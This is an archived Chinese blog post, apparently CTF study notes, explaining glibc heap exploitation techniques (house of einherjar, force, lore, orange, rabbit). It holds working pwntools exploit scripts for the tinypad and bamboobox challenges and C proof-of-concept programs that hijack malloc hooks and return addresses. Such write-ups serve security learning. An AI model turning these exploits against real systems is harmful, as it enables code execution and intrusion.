---
title: how2heap
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/49295
published_at: '2023-08-19'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- pwn
- how2heap
- heap
summary: hoe2heap!!
license: 版权归原作者所有
content_hash: sha256:a0a3f71c2d1f17e9b0a0923a3643055683f0d69918502a40cf60498cead414cd
---

> **原文标题**：how2heap
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/49295>
> **发布日期**：2023-08-19 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# house of einherjar

## 概要

**简介:**house of einherjar 是一种堆利用技术，由 `Hiroki Matsukuma` 提出。该堆利用技术可以强制使得 `malloc` 返回一个几乎任意地址的 chunk 。其主要在于滥用 `free` 中的后向合并操作（**合并低地址的 chunk**），从而使得尽可能避免碎片化。

**利用条件:**off-by-one(可写下一chunk的prev_size与prev_inuse位)

**利用效果:**得到一个几乎可以指向任何位置的chunk(要本身可写可控)

**有效版本:**ALL

## 原理

free函数向低地址chunk合并的操作如下

```c
/* consolidate backward */
if (!prev_inuse(p)) {
    prevsize = prev_size(p);
    size += prevsize;
    p = chunk_at_offset(p, -((long) prevsize));
    unlink(av, p, bck, fwd);
}
```

假设在内存由低到高有A与B两个chunk

且A能够改写B的prev_size与prev_inuse位

**unlink的chunk地址由以下代码决定**

`p = chunk_at_offset(p, -((long) prevsize));`

因为prevsize(**有符号数**)也是可控的

因此只需要在目标地址伪造fakechunk绕过unlink的检查即可

**完整性检查**:难以找到存储&A的内存,故选择fakechunk->fd=fakechunk->bk=fakechunk

**size检查:**通过fakechunk的size字段找到的nextchunk的prev_size字段是否等于fakechunk的size

![](./images/01.webp)

这样最后就能在unsortedbin中放入一个任意位置的chunk

不过这个chunk的size大概率无法通过unsorted取出时的检查

```c
if (__builtin_expect (victim->size <= 2 * SIZE_SZ, 0)
    || __builtin_expect (victim->size > av->system_mem, 0))
  malloc_printerr (check_action, "malloc(): memory corruption",
                   chunk2mem (victim), av);
```

因此还需要再次写这个chunk的size为一个合适且合法的值

## 2.29新限制

2.29向低地址合并操作代码如下

```c
if (!prev_inuse(p)) {
  prevsize = prev_size (p);
  size += prevsize;
  p = chunk_at_offset(p, -((long) prevsize));
  if (__glibc_unlikely (chunksize(p) != prevsize))
    malloc_printerr ("corrupted size vs. prev_size while consolidating");
  unlink_chunk (av, p);
}
```

可以发现多了一个检测(通过prevsize找到的chunk的size**?=**prevsize)

这就使得fakechunk的size必须和prevsize相同,而这样的话fakechunk的nextchunk必然还是原本的chunk,这样常常会使得fakechunk的size过大,从而被视作largebin进而会多出一些操作

因此,2.29及以后fakechunk的size字段必须和本chunk的prevsize相同

## 例题

**2016 Seccon tinypad**

保护pie没开

漏洞有off_by_null

个人第一想法其实是:没开pie且数据段上存放指针—->可以打unlink

写hook执行system(‘/bin/sh’)或onegadget

exp都快写好了,才发现一个致命的点———-写的时候长度是由strlen定的,malloc_hook默认是null,也就是说就算指向了malloc_hook也写不了

于是只能学习ctfwiki的做法了(其实如果按以上想法做根本就没用到house of einherjar的知识)

思路如下:

常规泄露heap地址,libc地址;并以此得到heap与tinypad的偏移,environ的符号地址,one_gadget等等

```py
add(0x80,b'1'*0x80)
p.recv()
add(0x80,b'2'*0x80)
p.recv()
add(0x80,b'3'*0x80)
p.recv()
add(0x80,b'4'*0x80)
delete(3)
p.recv()

delete(1)
p.recvuntil(b'Deleted.')
p.recvuntil(b'CONTENT: ')
#debug()
heap_addr=u64(p.recvuntil(b'\n',drop=True).ljust(8,b'\x00'))-0x120
p.recvuntil(b'CONTENT: ')
p.recvuntil(b'CONTENT: ')

libc.address=u64(p.recv(6).ljust(8,b'\x00'))-0x58-libc.symbols['__malloc_hook']-0x10
print(hex(libc.address))
print(hex(heap_addr))
delete(2)
delete(4)
tinypad=0x602040
prev_size=heap_addr-0x602040
environ=libc.symbols['__environ']
one_gadget=libc.address+0x45226
```

先申请四个chunk

```py
add(0x10,b'1'*0x10)
add(0x100,b'2'*0xf8+p64(0x11))#!!!
add(0x80,b'3'*0x80)
add(0x80,b'4'*0x80)
```

其中chunk2之所以要在尾部写p64(0x11))

是因为chunk2将用以free触发unlink,其后又会检测chunk2下一chunk的prev_inuse状态,写p64(0x11))用于off_by_null将chunk2的size改为0x100后继续维持后续chunk正常被寻找

```py
delete(1)
add(0x18,b'1'*0x10+p64(prev_size))
fakechunk=b'3'*0x20+p64(0)+p64(0x21)+p64(tinypad+0x20)*2+p64(0x20)#!!!
edit(3,fakechunk)
```

释放chunk1再重新分配以off_by_null写chunk2的size和prev_size

并将fakechunk写在tinypad上,注意绕过unlink检查(自己做的时候这里犯了个蠢,fake_size用偏移offset填充,使得通过size找到的chunk为chunk2,这样是能够绕过部分检查,但offset的大小使得chunk被视作largebin从而unlink多了一部分检查nextsize链,而我又没填充nextsize域)

`delete(2)`删除chunk2触发unlink使得tinypad被联入unsortedbin

此时fakechunk的大小显然不合规

于是

`edit(4,b'4'*0x20+p64(0)+p64(0x101)+p64(libc.symbols['__malloc_hook']+0x10+0x58)*2)`

将fakechunk的size改为能适中的大小

之后`add(0xf0,b'2'*0xd0+p64(666)+p64(environ)+b'a'*8+p64(0x602148))`将其申请出来并写memo1和memo2的指针

以此写main的返回地址

**exp:**

```py
from pwn import*
context.binary='./tinypad'
elf=ELF('./tinypad')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
p=process('./tinypad')

def add(size,content):
	p.sendline(b'A')
	p.recv()
	p.sendline(str(size).encode())
	p.recv()
	p.sendline(content)

def edit(idx,content):
	p.sendline(b'E')
	p.recv()
	p.sendline(str(idx).encode())
	p.recv()
	p.sendline(content)
	p.recv()
	p.sendline(b'Y')
	p.recv()

def delete(idx):
	p.sendline(b'D')
	p.recv()
	p.sendline(str(idx).encode())

def debug():
	gdb.attach(p)
	pause()

def quit():
	p.sendline(b'Q')

def exp():

	add(0x80,b'1'*0x80)
	p.recv()
	add(0x80,b'2'*0x80)
	p.recv()
	add(0x80,b'3'*0x80)
	p.recv()
	add(0x80,b'4'*0x80)
	delete(3)
	p.recv()

	delete(1)
	p.recvuntil(b'Deleted.')
	p.recvuntil(b'CONTENT: ')
	#debug()
	heap_addr=u64(p.recvuntil(b'\n',drop=True).ljust(8,b'\x00'))-0x120
	p.recvuntil(b'CONTENT: ')
	p.recvuntil(b'CONTENT: ')

	libc.address=u64(p.recv(6).ljust(8,b'\x00'))-0x58-libc.symbols['__malloc_hook']-0x10
	print(hex(libc.address))
	print(hex(heap_addr))
	delete(2)
	delete(4)
	tinypad=0x602040
	prev_size=heap_addr-0x602040
	environ=libc.symbols['__environ']
	one_gadget=libc.address+0x45226
	add(0x10,b'1'*0x10)
	add(0x100,b'2'*0xf8+p64(0x11))#!!!
	add(0x80,b'3'*0x80)
	add(0x80,b'4'*0x80)

	delete(1)
	add(0x18,b'1'*0x10+p64(prev_size))
	fakechunk=b'3'*0x20+p64(0)+p64(0x21)+p64(tinypad+0x20)*2+p64(0x20)#!!!
	edit(3,fakechunk)
	#debug()
	delete(2)
	#p.recv()
	print(hex(environ))
	#debug()
	edit(4,b'4'*0x20+p64(0)+p64(0x101)+p64(libc.symbols['__malloc_hook']+0x10+0x58)*2)
	#debug()
	print(p.recv())
	print(p.recv())
	print(p.recv())#too much,可以接收太多遗留信息了,以后函数尽量使用sendlineafter编写
	print(p.recv())
	#p.recvall()
	#debug()
	add(0xf0,b'2'*0xd0+p64(666)+p64(environ)+b'a'*8+p64(0x602148))
	#debug()

	p.recvuntil(b'INDEX: 1')
	p.recvuntil(b'CONTENT: ')
	main_ret=u64(p.recv(6).ljust(8,b'\x00'))-240
	print(hex(main_ret))
	edit(2,p64(main_ret))
	#debug()
	edit(1,p64(one_gadget))
	quit()
	p.interactive()
if __name__ == "__main__":
	exp()
```

# house of force

## 概要

**简介:**House Of Force 是一种堆利用方法,主要通过修改top_chunk的size足够大使得申请出一个偏移大小的chunk后,top_chunk更新到指向目标地址,当再次申请chunk时得到一个包含目标地址的chunk

**利用条件:**

1. 能够以溢出等方式控制到 top chunk 的 size 域
2. 能够自由地控制堆分配尺寸的大小

**利用效果:**得到一个几乎可以指向任何位置的chunk

**有效版本:**ALL

## 原理

House Of Force 产生的原因在于 glibc 对 top chunk 的处理,进行堆分配时,如果所有空闲的块都无法满足需求,那么就会从 top chunk 中分割出相应的大小作为堆块的空间。

那么，当使用 top chunk 分配堆块的 size 值是由用户控制的任意值时可以使得 top chunk 指向我们期望的任何位置，这就相当于一次任意地址写。

glibc 中，会对用户请求的大小和 top chunk 现有的 size 进行验证

```c
victim = av->top;
size = chunksize (victim);

if (__glibc_unlikely (size > av->system_mem))
  malloc_printerr ("malloc(): corrupted top size");

if ((unsigned long) (size) >= (unsigned long) (nb + MINSIZE))
  {
    remainder_size = size - nb;
    remainder = chunk_at_offset (victim, nb);
    av->top = remainder;
    set_head (victim, nb | PREV_INUSE |
              (av != &main_arena ? NON_MAIN_ARENA : 0));
    set_head (remainder, remainder_size | PREV_INUSE);

    check_malloced_chunk (av, victim, nb);
    void *p = chunk2mem (victim);
    alloc_perturb (p, bytes);
    return p;
  }
```

然而，如果可以篡改 size 为一个很大值，就可以轻松的通过这个验证，这也就是前面说的需要一个能够控制 top chunk size 域的漏洞。

一般的做法是把 top chunk 的 size 改为 - 1，因为在进行比较时会把 size 转换成**无符号数**，因此 -1 也就是说 unsigned long 中最大的数，所以无论如何都可以通过验证

之后会把 top 指针更新，接下来的堆块就会分配到这个位置，用户只要控制了这个指针就相当于实现任意地址写任意值 (write-anything-anywhere)。

与此同时，我们需要注意的是，topchunk 的 size 也会更新

所以，如果我们想要下次在指定位置分配大小为 x 的 chunk，我们需要确保 remainder_size 不小于 x+ MINSIZE。

### 示例1

**篡改 `malloc@got.plt` 实现劫持程序流程**

```
int main()
{
    long *ptr,*ptr2;
    ptr=malloc(0x10);
    ptr=(long *)(((long)ptr)+24);
    *ptr=-1;        // <=== 这里把top chunk的size域改为0xffffffffffffffff
    malloc(-4120);  // <=== 减小top chunk指针
    malloc(0x10);   // <=== 分配块实现任意地址写
}
```

首先，我们分配一个 0x10 字节大小的块

```
0x602000:   0x0000000000000000  0x0000000000000021 <=== ptr
0x602010:   0x0000000000000000  0x0000000000000000
0x602020:   0x0000000000000000  0x0000000000020fe1 <=== top chunk
0x602030:   0x0000000000000000  0x0000000000000000
```

之后把 top chunk 的 size 改为 0xffffffffffffffff，在真正的题目中，这一步可以通过堆溢出等漏洞来实现。 因为 -1 在补码中是以 0xffffffffffffffff 表示的，所以我们直接赋值 -1 就可以。

```
0x602000:   0x0000000000000000  0x0000000000000021 <=== ptr
0x602010:   0x0000000000000000  0x0000000000000000
0x602020:   0x0000000000000000  0xffffffffffffffff <=== top chunk size域被更改
0x602030:   0x0000000000000000  0x0000000000000000
```

注意此时的 top chunk 位置，当我们进行下一次分配的时候就会更改 top chunk 的位置到我们想要的地方

```
0x7ffff7dd1b20 <main_arena>:    0x0000000100000000  0x0000000000000000
0x7ffff7dd1b30 <main_arena+16>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b40 <main_arena+32>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b50 <main_arena+48>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b60 <main_arena+64>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b70 <main_arena+80>: 0x0000000000000000  0x0000000000602020 <=== top chunk此时一切正常
0x7ffff7dd1b80 <main_arena+96>: 0x0000000000000000  0x00007ffff7dd1b78
```

接下来我们执行`malloc(-4120);`，-4120 是怎么得出的呢？ 首先，我们需要明确要写入的目的地址，这里我编译程序后，0x601020 是 `malloc@got.plt` 的地址

```
0x601020:   0x00007ffff7a91130 <=== malloc@got.plt
```

所以我们应该将 top chunk 指向 0x601010 处，这样当下次再分配 chunk 时，就可以分配到 `malloc@got.plt` 处的内存了。

之后明确当前 top chunk 的地址，根据前面描述，top chunk 位于 0x602020，所以我们可以计算偏移如下

`0x601010-0x602020=-4112`

因此，我们当调用`malloc(-4120)`之后，我们可以观察到 top chunk 被抬高到我们想要的位置

```
0x7ffff7dd1b20 <main_arena>:\   0x0000000100000000  0x0000000000000000
0x7ffff7dd1b30 <main_arena+16>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b40 <main_arena+32>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b50 <main_arena+48>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b60 <main_arena+64>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b70 <main_arena+80>: 0x0000000000000000  0x0000000000601010 <=== 可以观察到top chunk被抬高
0x7ffff7dd1b80 <main_arena+96>: 0x0000000000000000  0x00007ffff7dd1b78
```

之后分配的块就会出现在 0x601010+0x10 的位置，也就是 0x601020 可以更改 got 表中的内容了。

但是需要注意的是，在被抬高的同时，**malloc@got 附近的内容也会被修改。**

```
set_head(victim, nb | PREV_INUSE |
        (av != &main_arena ? NON_MAIN_ARENA : 0));
```

### 示例2

在上一个示例中，演示了通过 HOF 使得 top chunk 的指针减小来修改位于其上面 (低地址) 的 got 表中的内容， 但是 HOF 其实也可以使得 top chunk 指针增大来修改位于高地址空间的内容，我们通过这个示例来演示这一点

```
int main()
{
    long *ptr,*ptr2;
    ptr=malloc(0x10);
    ptr=(long *)(((long)ptr)+24);
    *ptr=-1;                 <=== 修改top chunk size
    malloc(140737345551056); <=== 增大top chunk指针
    malloc(0x10);
}
```

我们可以看到程序代码与简单示例 1 基本相同，除了第二次 malloc 的 size 有所不同。 这次我们的目标是 malloc_hook，我们知道 malloc_hook 是位于 libc.so 里的全局变量值，首先查看内存布局

```
Start              End                Offset             Perm Path
0x0000000000400000 0x0000000000401000 0x0000000000000000 r-x /home/vb/桌面/tst/t1
0x0000000000600000 0x0000000000601000 0x0000000000000000 r-- /home/vb/桌面/tst/t1
0x0000000000601000 0x0000000000602000 0x0000000000001000 rw- /home/vb/桌面/tst/t1
0x0000000000602000 0x0000000000623000 0x0000000000000000 rw- [heap]
0x00007ffff7a0d000 0x00007ffff7bcd000 0x0000000000000000 r-x /lib/x86_64-linux-gnu/libc-2.23.so
0x00007ffff7bcd000 0x00007ffff7dcd000 0x00000000001c0000 --- /lib/x86_64-linux-gnu/libc-2.23.so
0x00007ffff7dcd000 0x00007ffff7dd1000 0x00000000001c0000 r-- /lib/x86_64-linux-gnu/libc-2.23.so
0x00007ffff7dd1000 0x00007ffff7dd3000 0x00000000001c4000 rw- /lib/x86_64-linux-gnu/libc-2.23.so
0x00007ffff7dd3000 0x00007ffff7dd7000 0x0000000000000000 rw-
0x00007ffff7dd7000 0x00007ffff7dfd000 0x0000000000000000 r-x /lib/x86_64-linux-gnu/ld-2.23.so
0x00007ffff7fdb000 0x00007ffff7fde000 0x0000000000000000 rw-
0x00007ffff7ff6000 0x00007ffff7ff8000 0x0000000000000000 rw-
0x00007ffff7ff8000 0x00007ffff7ffa000 0x0000000000000000 r-- [vvar]
0x00007ffff7ffa000 0x00007ffff7ffc000 0x0000000000000000 r-x [vdso]
0x00007ffff7ffc000 0x00007ffff7ffd000 0x0000000000025000 r-- /lib/x86_64-linux-gnu/ld-2.23.so
0x00007ffff7ffd000 0x00007ffff7ffe000 0x0000000000026000 rw- /lib/x86_64-linux-gnu/ld-2.23.so
0x00007ffff7ffe000 0x00007ffff7fff000 0x0000000000000000 rw-
0x00007ffffffde000 0x00007ffffffff000 0x0000000000000000 rw- [stack]
0xffffffffff600000 0xffffffffff601000 0x0000000000000000 r-x [vsyscall]
```

可以看到 heap 的基址在 0x602000，而 libc 的基址在 0x7ffff7a0d000，因此我们需要通过 HOF 扩大 top chunk 指针的值来实现对 malloc_hook 的写。 首先，由调试得知 __malloc_hook 的地址位于 0x7ffff7dd1b10 ，采取计算

`0x7ffff7dd1b00-0x602020-0x10=140737345551056` 经过这次 malloc 之后，我们可以观察到 top chunk 的地址被抬高到了 0x00007ffff7dd1b00

```
0x7ffff7dd1b20 <main_arena>:    0x0000000100000000  0x0000000000000000
0x7ffff7dd1b30 <main_arena+16>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b40 <main_arena+32>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b50 <main_arena+48>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b60 <main_arena+64>: 0x0000000000000000  0x0000000000000000
0x7ffff7dd1b70 <main_arena+80>: 0x0000000000000000  0x00007ffff7dd1b00 <=== top chunk
0x7ffff7dd1b80 <main_arena+96>: 0x0000000000000000  0x00007ffff7dd1b78
```

之后，我们只要再次分配就可以控制 0x7ffff7dd1b10 处的 __malloc_hook 值了

```
rax = 0x00007ffff7dd1b10

0x400562 <main+60>        mov    edi, 0x10
0x400567 <main+65>        call   0x400410 <malloc@plt>
```

## 2.31新限制

主要是对申请大小也有限制

**2.31以前:**

```c
/*
   Check if a request is so large that it would wrap around zero when
   padded and aligned. To simplify some other code, the bound is made
   low enough so that adding MINSIZE will also not wrap around zero.
 */

#define REQUEST_OUT_OF_RANGE(req)                                              \
    ((unsigned long) (req) >= (unsigned long) (INTERNAL_SIZE_T)(-2 * MINSIZE))
/* pad request bytes into a usable size -- internal version */
//MALLOC_ALIGN_MASK = 2 * SIZE_SZ -1
#define request2size(req)                                                      \
    (((req) + SIZE_SZ + MALLOC_ALIGN_MASK < MINSIZE)                           \
         ? MINSIZE                                                             \
         : ((req) + SIZE_SZ + MALLOC_ALIGN_MASK) & ~MALLOC_ALIGN_MASK)

/*  Same, except also perform argument check */

#define checked_request2size(req, sz)                                          \
    if (REQUEST_OUT_OF_RANGE(req)) {                                           \
        __set_errno(ENOMEM);                                                   \
        return 0;                                                              \
    }                                                                          \
    (sz) = request2size(req);
```

1. 需要绕过 REQUEST_OUT_OF_RANGE(req) 这个检测，即我们传给 malloc 的值在负数范围内，不得大于等于 -2 * MINSIZE(32位0x10,64位0x20)，这个一般情况下都是可以满足的。
2. 需要使得 `request2size`正好转换为目标地址对应偏移的大小,注意负数与无符号数的对应

这里需要注意的一个点是,虽然代码中request2size在REQUEST_OUT_OF_RANGE的后面,但是实际上运行中比较`((unsigned long) (req) >= (unsigned long) (INTERNAL_SIZE_T)(-2 * MINSIZE))`时,其实已经执行了request2size,也就是req已经是最终需要申请的大小

**2.31及以后:**

```c
static inline bool
checked_request2size (size_t req, size_t *sz) __nonnull (1)
{
  if (__glibc_unlikely (req > PTRDIFF_MAX))
    return false;
  *sz = request2size (req);
  return true;
}

#define PTRDIFF_MAX INT64_MAX
Expands to:
0x7FFFFFFFFFFFFFFF//有符号下最大的正整数
```

对申请大小的检测多了一道,需要不大于有符号下最大的正整数

也就是说不能申请一个负数了,该攻击手法不能向低地址申请任意chunk了

## 例题1

**bamboobox**

```
[*] '/home/aichch/pwn/bbb'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

程序有一个magic后门

程序虽然没有pie,但是堆基址依然会随机化,虽然可以泄露,并以此修改got表虽然可以做,但会更麻烦一点

程序在开始申请了一个chunk专门用于存放两个函数指针,分别是进入程序和退出程序时的提示信息

而且程序在edit时,输入大小是自己任意指定的

所以利用house of force

分配chunk到第一个chunk中并修改函数指针,并退出

即可触发magic

**exp:**

```py
from pwn import*

libc=ELF('/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so')
elf_path='./bbb'
elf=ELF(elf_path)
context.binary=elf_path
p=process(elf_path)

sla =lambda flag,content:p.sendlineafter(flag,content)
tbs =lambda content:str(content).encode()
sa  =lambda flag,content:p.sendafter(flag,content)

def cmd(choice):
	p.sendlineafter(b'Your choice:',tbs(choice))

def add(size,content):
	cmd(2)
	sla(b'item name:',tbs(size))
	sa(b'item:',content)

def show(idx):
	cmd(1)
	sla(str(idx).encode()+b' : ')

def delete(idx):
	cmd(4)
	sla(b'index of item:',tbs(idx))

def edit(idx,size,content):
	cmd(3)
	sla(b'of item:',tbs(idx))
	sla(b'item name:',tbs(size))
	sa(b'the item:',content)

def debug():
	gdb.attach(p)
	pause()

def exp():
	magic=0x400d49
	add(0x20, b"d")
	payload = 0x28 * b'a' + p64(0xffffffffffffffff)
	edit(0, 0x41, payload)
	offset=-0x30-0x20-0x8
	#debug()
	add(offset, b"d")

	add(0x10, p64(magic) * 2)
	print(p.recv())
	p.interactive()

if __name__=='__main__':
	exp()
```

## 例题2

**bcloud**

checksec

```
[*] '/home/aichch/pwn/bcloud'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
```

程序是一个笔记管理系统。首先，程序会进行一些初始化，设置用户的名字，组织，host。

程序主要有以下几个功能

1. 新建 note，根据用户的输入 x 申请 x+4 的空间作为 note 的大小。
2. 展示 note，啥功能也没有。。
3. 编辑 note，根据用户指定的 note 编辑对应的内容。
4. 删除 note，删除对应 note。
5. 同步 note，标记所有的 note 已经被同步。

然而在这五个功能中都没有明显可利用的漏洞,实际上漏洞在开始时。

在读取名字时是先读入到栈中然后再利用strcpy函数转移至堆中,都知道strcpy是遇到空字符才会停止,而栈中**存储堆的指针紧邻着name缓冲区**,这就意味着只要填满name缓冲区,就会将堆指针一起写到堆中

```c
unsigned int sub_80487A1()
{
  char s[64]; // [esp+1Ch] [ebp-5Ch] BYREF
  char *tmp; // [esp+5Ch] [ebp-1Ch]
  unsigned int v3; // [esp+6Ch] [ebp-Ch]

  v3 = __readgsdword(0x14u);
  memset(s, 0, 0x50u);
  puts("Input your name:");
  myread((int)s, 64, 10);
  tmp = (char *)malloc(0x40u);
  dworr_804B0CC_name = (int)tmp;
  strcpy(tmp, s);
  info(tmp);
  return __readgsdword(0x14u) ^ v3;
}
```

然后info又会将其打印出来,于是泄露了堆地址

之后的读取org和host同样是利用strcpy,不过是这次strcpy可以转移的长度更长可以利用其覆盖topchunk的size

之后

1. 利用 house of force 将 top chunk 分配至全局的 0x0804B0A0 的 &notesize-8 处，当再次申请内存时，便返回 notesize 地址处的内存，从而我们就可以控制所有 note 的大小以及对应的地址了。
2. 修改前三个 note 的大小为 16，并修改其指针为 free@got，atoi@got，atoi@got
3. 将 free@got 修改为 puts@plt。
4. 泄漏 atoi 地址。
5. 再次修改另外一个 atoi got 项为 system 地址，从而拿到 shell。

这题因为环境的原因只能到此为止,无法实操了

**总结主要就是对strcpy的利用,不遇到\x00就不停止**

# house of lore

## 概要

**简介:**House of Lore 攻击与 Glibc 堆管理中的 Small Bin 的机制紧密相关。

**利用条件:**

1. 能够控制smallbin最后一个chunk 的 bk 指针
2. 能够控制指定位置 chunk 的 fd 指针

**利用效果:**分配任意指定位置的 chunk，从而修改任意地址的内存。

**有效版本:**ALL

## 原理

当malloc申请的chunk在smallbin范围内时

```c
if (in_smallbin_range (nb))
  {
    idx = smallbin_index (nb);
    bin = bin_at (av, idx);

    if ((victim = last (bin)) != bin)
      {
        bck = victim->bk;
 if (__glibc_unlikely (bck->fd != victim))
   malloc_printerr ("malloc(): smallbin double linked list corrupted");
        set_inuse_bit_at_offset (victim, nb);
        bin->bk = bck;
        bck->fd = bin;
```

如果可以修改 small bin 的最后一个 chunk 的 bk 为我们指定内存地址的 fake chunk，

并且同时满足之后的 bck->fd == victim 的检测，那么就可以使得 small bin 的 bk 恰好为构造的 fake chunk。

也就是说，当下一次申请 small bin 的时候，就会分配到指定位置的 fake chunk。

## 示例

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

void jackpot(){ puts("Nice jump d00d"); exit(0); }

int main(int argc, char * argv[]){

  intptr_t* stack_buffer_1[4] = {0};//bck
  intptr_t* stack_buffer_2[3] = {0};

  intptr_t *victim = malloc(100);
  intptr_t *victim_chunk = victim-2;

  stack_buffer_1[0] = 0;
  stack_buffer_1[1] = 0;
  stack_buffer_1[2] = victim_chunk;
  stack_buffer_1[3] = (intptr_t*)stack_buffer_2;
  stack_buffer_2[2] = (intptr_t*)stack_buffer_1;

  void *p5 = malloc(1000);//阻止victim合并到top

  free((void*)victim);//到unsortedbin中

  void *p2 = malloc(1200);//victim从unsortedbin中被取出

  victim[1] = (intptr_t)stack_buffer_1; //bk

  void *p3 = malloc(100);//触发,下一次取出就是取出fakechunk
  char *p4 = malloc(100);//p4就是(intptr_t*)stack_buffer_1 + 2

  intptr_t sc = (intptr_t)jackpot;
  memcpy((p4+40), &sc, 8);

}
```

# house of orange

## 概要

**简介:**House of Orange 的利用比较特殊，首先需要目标漏洞是堆上的漏洞但是特殊之处在于题目中不存在 free 函数或其他释放堆块的函数。我们知道一般想要利用堆漏洞，需要对堆块进行 malloc 和 free 操作，但是在 House of Orange 利用中无法使用 free 函数，因此 House of Orange 核心就是通过漏洞利用获得 free 的效果。

**利用条件:**

1. 要能够申请一个比top_size更大但是小于0x20000的size(任意大小申请,多次申请,top-size修改)

**利用效果:**在无free下放入一个chunk到unsortedbin中

**有效版本:**ALL

## 原理

House of Orange 的核心在于在没有 free 函数的情况下得到一个释放的堆块 (unsorted bin)。 这种操作的原理简单来说是当前堆的 top chunk 尺寸不足以满足申请分配的大小的时候，原来的 top chunk 会被释放并被置入 unsorted bin 中，通过这一点可以在没有 free 函数情况下获取到 unsorted bins。

我们来看一下这个过程的详细情况，我们假设目前的 top chunk 已经不满足 malloc 的分配需求。 首先我们在程序中的`malloc`调用会执行到 libc.so 的`_int_malloc`函数中，在`_int_malloc`函数中，会依次检验 fastbin、small bins、unsorted bin、large bins 是否可以满足分配要求，因为尺寸问题这些都不符合。接下来`_int_malloc`函数会试图使用 top chunk，在这里 top chunk 也不能满足分配的要求，因此会执行如下分支。

```
/*
Otherwise, relay to handle system-dependent cases
*/
else {
      void *p = sysmalloc(nb, av);
      if (p != NULL && __builtin_expect (perturb_byte, 0))
        alloc_perturb (p, bytes);
      return p;
}
```

此时 ptmalloc 已经不能满足用户申请堆内存的操作，需要执行 sysmalloc 来向系统申请更多的空间。 但是对于堆来说有 mmap 和 brk 两种分配方式，我们需要让堆以 **brk** 的形式拓展，之后原有的 top chunk 会被置于 unsorted bin 中。

综上，我们要实现 brk 拓展 top chunk，但是要实现这个目的需要绕过一些 libc 中的 check。 首先，malloc 的尺寸不能大于`mmp_.mmap_threshold`

```
if ((unsigned long)(nb) >= (unsigned long)(mp_.mmap_threshold) && (mp_.n_mmaps < mp_.n_mmaps_max))
```

如果所需分配的 chunk 大小大于 mmap 分配阈值，默认为 **128K**，并且当前进程使用 mmap() 分配的内存块小于设定的最大值，将使用 mmap() 系统调用直接向操作系统申请内存。

**在 sysmalloc 函数中存在对 top chunk size 的 check，如下**

```
assert((old_top == initial_top(av) && old_size == 0) ||
     ((unsigned long) (old_size) >= MINSIZE &&
      prev_inuse(old_top) &&
      ((unsigned long)old_end & pagemask) == 0));
```

这里检查了 top chunk 的合法性，如果第一次调用本函数，top chunk 可能没有初始化，所以可能 old_size 为 0。 如果 top chunk 已经初始化了，那么 top chunk 的大小**必须大于等于 MINSIZE**，因为 top chunk 中包含了 fencepost，所以 top chunk 的大小必须要大于 MINSIZE。其次 **top chunk 必须标识前一个 chunk 处于 inuse 状态**，并且 **top chunk 的结束地址必定是页对齐的**。此外 top chunk 除去 fencepost 的大小必定要小于所需 chunk 的大小，否则在_int_malloc() 函数中会使用 top chunk 分割出 chunk。

总结一下伪造的 top chunk size 的要求

1. **伪造的 size 必须要对齐到内存页**
2. size 要大于等于 MINSIZE
3. size 要小于之后申请的 chunk size + MINSIZE
4. size 的 prev inuse 位必须为 1

之后原有的 top chunk 就会执行`_int_free`从而顺利进入 unsorted bin 中。

## 例题

**2016 hiton house of orange**

# house of rabbit

## 概要

**简介:**House of rabbit 是一种伪造堆块的技术，一般运用在 fastbin attack 中，因为 unsorted bin 等其它的 bin 有更好的利用手段。

**利用条件:**

1. 可以修改 fastbin 的 fd 指针或 size
2. 可以触发 malloc consolidate

**利用效果:**overlap

**有效版本:**2.27以前

**失效原因:**2.27及以后malloc_consolidate也开始进行检查了

## 原理

fastbin 中会把相同的 size 的被释放的堆块用一个单向链表管理，分配的时候会检查 size 是否合理，如果不合理程序就会异常退出。

而 house of rabbit 就利用了在 malloc consolidate 的时候 fastbin 中的堆块进行合并时 size 没有进行检查从而伪造一个假的堆块，为进一步的利用做准备

`POC 1`: modify the size of fastbin chunk

```
unsigned long* chunk1=malloc(0x40); //0x602000
unsigned long* chunk2=malloc(0x40); //0x602050
malloc(0x10);
free(chunk1);
free(chunk2);

chunk1[-1]=0xa1; //modify chunk1 size to be 0xa1
malloc(0x1000);  //allocate a large chunk, trigger malloc consolidate
```

`POC 2`:modify FD pointer

```
unsigned long* chunk1=malloc(0x40); //0x602000
unsigned long* chunk2=malloc(0x100);//0x602050

chunk2[1]=0x31; //fake chunk size 0x30
chunk2[7]=0x21  //fake chunk's next chunk
chunk2[11]=0x21 //fake chunk's next chunk's next chuck

free(chunk1);
chuck1[0]=0x602060;// modify the fd of chunk1
malloc(5000);// malloc a  big chunk to trigger malloc consolidate
```

原理很简单，就是通过修改 fastbin chunk 的 size(如上面的 POC 1 所示) 直接构造 overlap chunk，或者修改 fd(如面的 POC 2 所示)，让它指向一个 fake chunk，触发 malloc consolidate 之后让这个 fake chunk 成为一个合法的 chunk。

## 例题

**HITB-GSEC-XCTF 2018 mutepig**

# house of roman

## 概要

